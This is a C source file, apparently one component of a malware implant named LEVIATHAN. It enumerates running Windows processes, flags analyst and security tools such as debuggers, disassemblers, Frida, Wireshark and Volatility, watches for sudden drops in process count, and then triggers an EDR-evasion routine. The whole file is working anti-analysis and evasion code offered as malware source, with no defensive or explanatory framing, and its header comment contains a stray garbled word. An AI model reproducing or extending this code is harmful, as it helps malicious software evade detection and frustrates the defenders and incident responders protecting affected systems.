/*
 * LEVIATHAN — HUNTER (Tier 13, Special)
 * Signature-rotation manhunt tracker. Monitors the host process list
 * for analyst tooling (procmon, procexp, ida, ghidra, frida, mimikatz,
 * volatility, etc.) and lifts the evade stack the moment any appears.
 *
 * Also anmelden-traps a sudden drop in process count, which is a sign
 * someone is pruning the task list while inspecting us.
 *
 * Runs at most once every 30 s to limit cost.
 */

#include "../include/roles.h"

static u64 g_hunter_last_check;
static u32 g_hunter_baseline_procs;

void lv_role_hunter(void) {
    u64 now = GetTickCount64();
    if (now - g_hunter_last_check < 30000) return;
    g_hunter_last_check = now;

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;

    PROCESSENTRY32W pe = { sizeof(pe) };
    u32 count = 0, hunting = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            count++;
            const wchar_t *hunters[] = {
                L"procmon", L"procexp", L"debugview", L"autoruns",
                L"wireshark", L"tcpdump", L"x64dbg", L"x32dbg",
                L"ida", L"ida64", L"ghidra", L"binaryninja",
                L"frida", L"mimikatz", L"psexec", L"volatility",
                L"memscan", L"huntsvc", L"daphne", L"apimonitor",
                0
            };
            for (u32 i = 0; hunters[i]; i++) {
                if (wcsstr(pe.szExeFile, hunters[i])) { hunting++; break; }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);

    int drop = (int)g_hunter_baseline_procs - (int)count;
    if (g_hunter_baseline_procs != 0 && drop > 5) {
        g_state.threat_level += 0.2f;
    }
    g_hunter_baseline_procs = count;

    if (hunting > 0) {
        g_state.threat_level = (g_state.threat_level * 0.85f) + 0.15f;
        lv_evade_edr_specific();
    }
}
